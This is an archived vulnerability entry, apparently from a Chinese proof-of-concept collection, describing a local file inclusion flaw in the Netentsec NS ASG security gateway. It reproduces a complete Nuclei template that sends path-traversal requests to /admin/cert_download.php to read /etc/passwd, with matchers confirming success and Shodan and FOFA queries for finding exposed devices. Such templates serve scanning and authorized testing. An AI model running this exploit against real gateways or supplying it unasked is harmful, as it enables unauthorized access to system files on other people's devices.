---
title: 'nsasg-arbitrary-file-read: NS ASG - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: netentsec
product: NS ASG
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/ns-asg-file-read.yaml
biupoc_url: https://poc.biu.life/ti/G6H_rHVBn0G74lBMZEgYzmJEngJ9RHzGDURGoUxVJ7mGewfSoyki2lORvW3zoB0tCGOYbLOq4IsyHwYMZseAzhvEt6oqzZzig9kT3YkttA
references:
- https://www.scribd.com/document/750003702/nykaa
- https://github.com/projectdiscovery/nuclei-templates
- https://github.com/pikpikcu
- https://github.com/ritikchaddha
---

# nsasg-arbitrary-file-read: NS ASG - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/G6H_rHVBn0G74lBMZEgYzmJEngJ9RHzGDURGoUxVJ7mGewfSoyki2lORvW3zoB0tCGOYbLOq4IsyHwYMZseAzhvEt6oqzZzig9kT3YkttA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：NS ASG
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

NS ASG is vulnerable to local file inclusion.

## PoC

```yaml
id: nsasg-arbitrary-file-read

info:
  name: NS ASG - Local File Inclusion
  author: pikpikcu,ritikchaddha
  severity: high
  description: NS ASG is vulnerable to local file inclusion.
  reference:
    - https://zhuanlan.zhihu.com/p/368054963
    - http://wiki.xypbk.com/Web%E5%AE%89%E5%85%A8/%E7%BD%91%E5%BA%B7%20NS-ASG%E5%AE%89%E5%85%A8%E7%BD%91%E5%85%B3/%E7%BD%91%E5%BA%B7%20NS-ASG%E5%AE%89%E5%85%A8%E7%BD%91%E5%85%B3%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
    cpe: cpe:2.3:h:netentsec:ns-asg:*:*:*:*:*:*:*:*
  metadata:
    max-request: 2
    shodan-query: http.title:“NS-ASG”
    fofa-query: app="网康科技-NS-ASG安全网关"
    product: ns-asg
    vendor: netentsec
  tags: nsasg,lfi,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/admin/cert_download.php?file=pqpqpqpq.txt&certfile=../../../../../../../../etc/passwd"
      - "{{BaseURL}}/admin/cert_download.php?file=pqpqpqpq.txt&certfile=cert_download.php"

    stop-at-first-match: true

    matchers-condition: or
    matchers:
      - type: regex
        regex:
          - "root:.*:0:0:"

      - type: word
        part: body
        words:
          - "$certfile"
          - "application/pdf"
        condition: and
# digest: 490a0046304402201aa441d5390629de3a6981250c7631168a7051b4e65586b796d4227fcf43ce7a02207320961070dbe10312f3e529e842b980aef958ebdebc242b60f41c3527ab2ff1:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_nsasg-arbitrary-file-read-ns-asg-local-file-inclusion.yaml`](../../pocs/2025/2025_nsasg-arbitrary-file-read-ns-asg-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/ns-asg-file-read.yaml
- https://www.scribd.com/document/750003702/nykaa
- https://github.com/projectdiscovery/nuclei-templates
- https://github.com/pikpikcu
- https://github.com/ritikchaddha
